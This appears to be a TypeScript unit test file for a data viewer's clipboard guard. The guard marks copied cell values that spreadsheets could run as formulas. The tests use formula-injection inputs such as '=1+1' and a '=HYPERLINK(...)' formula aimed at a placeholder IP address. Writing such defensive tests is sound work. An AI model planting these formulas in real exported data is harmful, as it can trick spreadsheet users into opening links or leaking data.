    await page.copyCellsToClipboard();
    const expected = page.flavors.splice(0);
    assert.strictEqual(expected.length, 1);
    assert.ok(expected[0]['text/html'].includes(TEXT));
    for (const answer of [async () => false, async () => { throw new Error('ERR_COPY_REFUSED: no recent input'); }]) {
        await withShellCopies(answer, async (bodies) => {
            await page.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 1);
        });
        assert.deepStrictEqual(page.writes.splice(0), [expected[0]['text/plain']]);
        assert.deepStrictEqual(page.flavors.splice(0), expected);
    }
    // Without focus, or with a copy made after it, it leaves the clipboard as it is.
    await withShellCopies(async () => false, async (bodies) => {
        page.focus.focused = false;
        await page.copyCellsToClipboard();
        await afterCopy();
        page.focus.focused = true;
        assert.strictEqual(bodies.length, 1);
        assert.deepStrictEqual(page.flavors.splice(0), []);
        await page.copyCellsToClipboard();
        page.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: 'plain' }];
        page.state.gridData[0][1] = 'plain';
        await page.copyCellsToClipboard();
        await afterCopy();
        // The first copy's HTML is not written over the second's text.
        assert.deepStrictEqual(page.flavors.splice(0), []);
        assert.strictEqual(page.writes.at(-1), 'plain');
    });
});

for (const type of ['copy', 'cut']) {
    it(`leaves the clipboard alone when a ${type} of the document came after the copy the shell did not take`, async () => {
        const page = await captureClipboard();
        loadGrid(page.state, ['note', 'n'], HOSTILE);
        selectAllCells(page.state);
        const event = () => page.dispatch(type);
        // Between the copy's text and the shell's refusal, and before the ticket is refused.
        await withShellCopies(async () => { event(); return false; }, async (bodies) => {
            await page.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 1);
        });
        assert.deepStrictEqual(page.flavors, []);
        assert.strictEqual(page.writes.splice(0).length, 1);
        await withShellCopies(async () => true, async () => {
            await page.copyCellsToClipboard();
            await afterCopy();
            await afterCopy();
        }, () => new Promise(resolve => setTimeout(() => { event(); resolve(null); }, 0)));
        assert.deepStrictEqual(page.flavors, []);
        assert.strictEqual(page.writes.splice(0).length, 1);
        // One that came before the copy does not stop it, nor does the copy
        // event the page's own write goes through.
        event();
        for (let copies = 0; copies < 2; copies++) {
            await withShellCopies(async () => false, async () => {
                await page.copyCellsToClipboard();
                await afterCopy();
            });
            assert.strictEqual(page.flavors.splice(0).length, 1);
        }
    });
}

it('builds the shell\'s body from what the copy noted as its text was built, with no test of its own a cell', async () => {
    // The body's lengths and marks are noted while the text is built, and the
    // cells holding a tab or line break found from the text by indexOf: the
    // regular-expression tests a copy needing the HTML runs do not grow with
    // its cells. A deterministic count, not a timing.
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const tests = async (rowCount: number) => {
        loadGrid(state, ['name', 'city', 'amount'], Array.from({ length: rowCount }, (_, i) => [i + 1,
            i === 0 ? '=1+1' : 'customer ' + i, i === 1 ? 'line one\nline two' : 'Via Roma ' + i + ', Milano', i * 7.25]));
        let count = 0;
        await withShellCopies(async () => true, async (bodies) => {
            state.selectedCells = [];
            state.selectedRowIds = new Set(state.gridData.map((row: unknown[]) => row[0]));
            const test = RegExp.prototype.test;
            RegExp.prototype.test = function (this: RegExp, value: string) { count++; return test.call(this, value); };
            try {
                await clipboard.copySelectedRowsToClipboard();
                await afterCopy();
                selectAllCells(state);
                await clipboard.copyCellsToClipboard();
                await afterCopy();
            } finally {
                RegExp.prototype.test = test;
            }
            assert.strictEqual(bodies.length, 2);
        });
        clipboard.writes.length = 0;
        return count;
    };
    await tests(2000);
    const few = await tests(10);
    const many = await tests(2000);
    assert.strictEqual(many, few);
});

it('copies a selection with cells left out, or one cell selected twice, as 4d9d880 did', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    loadGrid(state, ['a', 'b', 'c'], [[1, 'a1', 'b1', 'c1'], [2, 'a2', '=b2', 'c2'], [3, 'a3', 'b3', 'c3']]);
    const cell = (rowIdx: number, colIdx: number) => ({ rowIdx, colIdx, rowId: rowIdx + 1, value: state.gridData[rowIdx][colIdx + 1] });
    // Rows 0 and 2, columns 0 and 2, two of the four cells, one twice; and a
    // cell of a row no longer on the page, in column 1.
    state.selectedCells = [cell(2, 2), cell(0, 0), cell(0, 0), { rowIdx: 9, colIdx: 1, rowId: 10, value: 'gone' }];
    await clipboard.copyCellsToClipboard();
    // Its column still counts, as at 4d9d880.
    assert.deepStrictEqual(clipboard.writes.splice(0), ['a1\t\t\n\t\tc3']);
    // The marked cell in a column of its own.
    state.selectedCells = [cell(1, 1), cell(0, 0)];
    await clipboard.copyCellsToClipboard();
    assert.deepStrictEqual(clipboard.writes, []);
    assert.strictEqual(clipboard.flavors.splice(0)[0]['text/plain'], 'a1\t\n\t=b2');
});

it('writes a copy the shell cannot take itself: a lone surrogate', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note'], [[1, '=1+1\uD800']]);
    clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: '=1+1\uD800' }];
    await withShellCopies(async () => true, async (bodies) => {
        await clipboard.copyCellsToClipboard();
        await afterCopy();
        assert.strictEqual(bodies.length, 0);
    });
    assert.deepStrictEqual(clipboard.writes.splice(0), ['=1+1\uD800']);
    assert.strictEqual(clipboard.flavors.splice(0)[0]['text/plain'], '=1+1\uD800');
});

it('hands the shell a copy whose own work passes a second, with the ticket its key press asked for', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note'], [[1, '=1+1']]);
    clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: '=1+1' }];
    const now = performance.now;
    let calls = 0;
    // Each reading of the clock a second after the last.
    performance.now = () => 1000 * ++calls;
    try {
        await withShellCopies(async () => true, async (bodies, tickets) => {
            await clipboard.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 1);
            assert.deepStrictEqual(tickets, [ticketsIssued]);
        });
    } finally {
        performance.now = now;
    }
    assert.deepStrictEqual(clipboard.writes.splice(0), ['=1+1']);
    assert.deepStrictEqual(clipboard.flavors.splice(0), []);
});

it('asks for the ticket as the copy starts, before its text, and sends each copy its own number', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE);
    const asked: number[] = [];
    let answer: (number: number) => void = () => {};
    await withShellCopies(async () => true, async (bodies, tickets) => {
        selectAllCells(clipboard.state);
        const copying = clipboard.copyCellsToClipboard();
        // Asked synchronously, from the copy's first step: no text is built or written yet.
        assert.deepStrictEqual(asked, [0]);
        await copying;
        // The text is written while the ticket is still on its way; the body waits for it.
        assert.strictEqual(clipboard.writes.length, 1);
        await afterCopy();
        assert.strictEqual(bodies.length, 0);
        answer(41);
        await afterCopy();
        assert.deepStrictEqual(tickets, [41]);
        clipboard.state.selectedCells = [];
        clipboard.state.selectedRowIds = new Set(HOSTILE.map(row => row[0]));
        const rows = clipboard.copySelectedRowsToClipboard();
        assert.deepStrictEqual(asked, [0, 1]);
        answer(42);
        await rows;
        await afterCopy();
        assert.deepStrictEqual(tickets, [41, 42]);
    }, () => {
        asked.push(asked.length);
        return new Promise(resolve => { answer = resolve; });
    });
});

it('writes both flavors itself when the shell gives the copy no ticket, and sends it no body', async () => {
    const page = await captureClipboard();
    loadGrid(page.state, ['note', 'n'], HOSTILE);
    selectAllCells(page.state);
    await page.copyCellsToClipboard();
    const expected = page.flavors.splice(0);
    for (const ticket of [async () => { throw new Error('ERR_COPY_REFUSED: no recent input'); }, async () => null, async () => 'yes']) {
        await withShellCopies(async () => true, async (bodies) => {
            await page.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 0);
        }, ticket);
        assert.deepStrictEqual(page.writes.splice(0), [expected[0]['text/plain']]);
        assert.deepStrictEqual(page.flavors.splice(0), expected);
    }
});

it('writes the copy itself when its body for the shell cannot be made, and tells a lone surrogate without isWellFormed', async () => {
    const clipboard = await captureClipboard();
    const isWellFormed = Object.getOwnPropertyDescriptor(String.prototype, 'isWellFormed');
    try {
        loadGrid(clipboard.state, ['note'], [[1, '=1+1']]);
        clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: '=1+1' }];
        // A builder that throws: the copy is the page's own, never a failed one.
        Object.defineProperty(String.prototype, 'isWellFormed', { configurable: true, writable: true, value() { throw new Error('boom'); } });
        await withShellCopies(async () => true, async (bodies) => {
            await clipboard.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 0);
        });
        const written = clipboard.flavors.splice(0);
        assert.strictEqual(written.length, 1);
        assert.strictEqual(written[0]['text/plain'], '=1+1');
        assert.ok(written[0]['text/html'].includes(TEXT));

        // A webview with no isWellFormed (WebKit before Safari 16.4).
        delete (String.prototype as any).isWellFormed;
        await withShellCopies(async () => true, async (bodies) => {
            await clipboard.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 1);
            loadGrid(clipboard.state, ['note'], [[1, '=1+1\uDC00']]);
            clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: '=1+1\uDC00' }];
            await clipboard.copyCellsToClipboard();
            await afterCopy();
            assert.strictEqual(bodies.length, 1);
        });
        assert.strictEqual(clipboard.flavors.splice(0)[0]['text/plain'], '=1+1\uDC00');
    } finally {
        if (isWellFormed) Object.defineProperty(String.prototype, 'isWellFormed', isWellFormed);
    }
});

// The shell builds a copy's HTML (src-tauri/src/clipboard.rs) from the body
// the page sends (shellCopyBody): this fixture holds, for a set of row,
// cell and one-cell copies, the cells, which need the text mark, the HTML the
// page writes and the body the page sends the shell (hex), which the shell's
// tests read and build the same HTML from.
// SQLX_WRITE_COPY_HTML_FIXTURE=1 writes it again from this code.
const COPY_HTML_FIXTURE = path.resolve(import.meta.dirname, '../../../src-tauri/tests/fixtures/copy-html.json');

it('sends the shell the body its fixture holds, and writes the HTML it holds (src-tauri/tests/fixtures/copy-html.json)', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const { backendApi } = await import(apiModulePath) as { backendApi: Record<string, unknown> };
    const bodies: Uint8Array[] = [];
    // A shell that takes the body and writes nothing: the page then writes the
    // HTML itself, so one copy gives both.
    backendApi.copyTicket = async () => 1;
    backendApi.writeCopy = async (body: Uint8Array) => { bodies.push(body); return false; };
    const random = seeded(20261209);
    const parts = ['=', '\uFF1D', '-', '+', '@', '5', '.', ',', 'e', 'a', ' ', '  ', '\u00A0', '\u200B', '\u{1F600}', '\u{E0001}',
        '\t', '\n', '\r', '\r\n', '&', '<', '>', '"', "'", '&amp;', '<b>x</b>', '\u0000', '\u001F', 'ü', '世界', '-12.50', '=SUM(A1)', ' lead', 'trail '];
    const value = () => Array.from({ length: Math.floor(random() * 5) }, () => parts[Math.floor(random() * parts.length)]).join('');
    const cases: Array<{ copy: string; cells: string[][]; marks: boolean[][]; html: string; body: string }> = [];
    const hex = (bytes: Uint8Array) => Buffer.from(bytes.buffer, bytes.byteOffset, bytes.byteLength).toString('hex');
    try {
        for (const copy of ['rows', 'cells', 'cell'] as const) {
            const wanted = { rows: 300, cells: 100, cell: 50 }[copy];
            for (let found = 0; found < wanted;) {
                const width = 1 + Math.floor(random() * 3);
                const columns = Array.from({ length: width }, () => value());
                const rows = Array.from({ length: 1 + Math.floor(random() * 3) }, (_, i) => [i + 1, ...Array.from({ length: width }, value)]);
                loadGrid(state, columns, rows);
                state.selectedCells = [];
                state.selectedRowIds = new Set();
                if (copy === 'rows') {
                    state.selectedRowIds = new Set(rows.map(row => row[0]));
                    await clipboard.copySelectedRowsToClipboard();
                } else if (copy === 'cells') {
                    selectAllCells(state);
                    await clipboard.copyCellsToClipboard();
                } else {
                    state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: rows[0][1] }];
                    await clipboard.copyCellsToClipboard();
                }
                await afterCopy();
                const html = clipboard.flavors[0]?.['text/html'];
                const text = clipboard.flavors[0]?.['text/plain'] ?? clipboard.writes[0];
                const body = bodies[0];
                assert.ok(bodies.length <= 1 && clipboard.flavors.length <= 1);
                clipboard.writes.length = 0;
                clipboard.flavors.length = 0;
                bodies.length = 0;
                if (html === undefined) {
                    // No cell needs the mark: the text alone, and the shell is sent nothing.
                    assert.strictEqual(body, undefined);
                    continue;
                }
                assert.ok(body instanceof Uint8Array, copy);
                // One selected cell is copied as it is; more have a tab or line
                // break in a value written as a space, so the text splits into them.
                const cells = copy === 'rows' ? [columns, ...rows.map(row => row.slice(1).map(String))]
                    : state.selectedCells.length === 1 ? [[text]]
                        : text.split('\n').map(line => line.split('\t'));
                assert.strictEqual(cells.map(row => row.join('\t')).join('\n'), text);
                cases.push({ copy, cells, marks: cells.map(row => row.map(cellNeedsMark)), html, body: hex(body) });
                found++;
            }
        }
    } finally {
        delete backendApi.copyTicket;
        delete backendApi.writeCopy;
    }
    const text = '{"generator": "viewer/tests/unit/clipboard_spreadsheet_guard.test.ts", "cases": [\n' +
        cases.map(entry => JSON.stringify(entry)).join(',\n') + '\n]}\n';
    if (process.env.SQLX_WRITE_COPY_HTML_FIXTURE === '1') writeFileSync(COPY_HTML_FIXTURE, text);
    assert.strictEqual(readFileSync(COPY_HTML_FIXTURE, 'utf8'), text);
});

/** A copy the browser is about to make of the text selected in the page (guardSelectedTextCopy). */
function selectedTextCopy(selected: string, { field = false, handled = false } = {}) {
    (globalThis as any).document.getSelection = () => ({ toString: () => selected });
    const data: Record<string, string> = {};
    const event = {
        defaultPrevented: handled,
        clipboardData: { setData(type: string, value: string) { data[type] = value; } },
        target: { closest: (selector: string) => (field && /input|textarea|contenteditable/.test(selector) ? {} : null) },
        preventDefault() { event.defaultPrevented = true; }
    };
    return { event, data };
}

it('writes a copy of text selected with the mouse as the grid writes its own, when a piece of it could be a formula', async () => {
    await captureClipboard();
    const { guardSelectedTextCopy } = await import(clipboardModulePath);

    // From the second cell of a row to the first of the next: the browser puts
    // a tab between cells and a line break between rows, and the rows differ in length.
    const across = selectedTextCopy('=1+1\tb\n2\tx\ty');
    guardSelectedTextCopy(across.event);
    assert.strictEqual(across.event.defaultPrevented, true);
    assert.strictEqual(across.data['text/plain'], '=1+1\tb\t\n2\tx\ty');
    assert.strictEqual(across.data['text/html'], '<meta charset="utf-8"><table>' +
        `<tr>${TEXT}=1+1</td><td>b</td><td></td></tr><tr><td>2</td><td>x</td><td>y</td></tr></table>`);

    const one = selectedTextCopy('=HYPERLINK("http://203.0.113.9/","x")');
    guardSelectedTextCopy(one.event);
    assert.strictEqual(one.data['text/plain'], '=HYPERLINK("http://203.0.113.9/","x")');
    assert.ok(one.data['text/html'].includes(`${TEXT}=HYPERLINK(`), one.data['text/html']);
});

it('leaves any other copy to the browser: ordinary text, a text field or editor, one already handled', async () => {
    await captureClipboard();
    const { guardSelectedTextCopy } = await import(clipboardModulePath);
    for (const [selected, options] of [
        ['Alice\t-5\n-12.50\t1.5', {}],
        ['', {}],
        ['=1+1', { field: true }]
    ] as const) {
        const copy = selectedTextCopy(selected, options);
        guardSelectedTextCopy(copy.event);
        assert.strictEqual(copy.event.defaultPrevented, false, selected);
        assert.deepStrictEqual(copy.data, {}, selected);
    }
    const handled = selectedTextCopy('=1+1', { handled: true });
    guardSelectedTextCopy(handled.event);
    assert.deepStrictEqual(handled.data, {});
});

it('sends the shell the cells of a copy of selected text, as the grid\'s own copy does', async () => {
    const clipboard = await captureClipboard();
    const { guardSelectedTextCopy } = await import(clipboardModulePath);
    const { backendApi } = await import(apiModulePath);
    const bodies: Uint8Array[] = [];
    backendApi.copyTicket = async () => 7;
    backendApi.writeCopy = async (body: Uint8Array, number: number) => { assert.strictEqual(number, 7); bodies.push(body); return true; };
    try {
        const copy = selectedTextCopy('=1+1\tb\n2');
        guardSelectedTextCopy(copy.event);
        // Guarded already by what the event wrote, should the rest be refused.
        assert.ok(copy.data['text/html'].includes(`${TEXT}=1+1</td>`));
        for (let turn = 0; turn < 5; turn++) await new Promise(resolve => setTimeout(resolve, 0));
        assert.deepStrictEqual(clipboard.writes, ['=1+1\tb\n2\t']);
        assert.strictEqual(bodies.length, 1);
        const head = new DataView(bodies[0].buffer, bodies[0].byteOffset);
        assert.deepStrictEqual([head.getUint32(8, true), head.getUint32(12, true)], [2, 2]);
        assert.deepStrictEqual([0, 1, 2, 3].map(cell => head.getUint32(16 + cell * 4, true)), [4, 1, 1, 0]);
        assert.strictEqual(bodies[0][32], 1, 'the first cell alone is marked');
        assert.strictEqual(new TextDecoder().decode(bodies[0].subarray(33)), '=1+1\tb\n2\t');
    } finally {
        delete backendApi.copyTicket;
        delete backendApi.writeCopy;
    }
});

it('keeps what the event of a copy of selected text wrote when the shell gives it no ticket, or another copy followed', async () => {
    const clipboard = await captureClipboard();
    const { guardSelectedTextCopy } = await import(clipboardModulePath);
    const { backendApi } = await import(apiModulePath);
    const bodies: Uint8Array[] = [];
    backendApi.writeCopy = async (body: Uint8Array) => { bodies.push(body); return true; };
    const settle = async () => { for (let turn = 0; turn < 5; turn++) await new Promise(resolve => setTimeout(resolve, 0)); };
    try {
        backendApi.copyTicket = async () => { throw new Error('no fresh input'); };
        const refused = selectedTextCopy('=1+1');
        guardSelectedTextCopy(refused.event);
        await settle();
        assert.ok(refused.data['text/html'].includes(`${TEXT}=1+1</td>`));
        assert.deepStrictEqual(clipboard.writes, []);

        let issue!: (number: number) => void;
        backendApi.copyTicket = () => new Promise<number>(resolve => { issue = resolve; });
        guardSelectedTextCopy(selectedTextCopy('=2+2').event);
        await settle();
        clipboard.dispatch('copy');
        issue(8);
        await settle();
        assert.deepStrictEqual(clipboard.writes, []);
        assert.strictEqual(bodies.length, 0);
    } finally {
        delete backendApi.copyTicket;
        delete backendApi.writeCopy;
    }
});
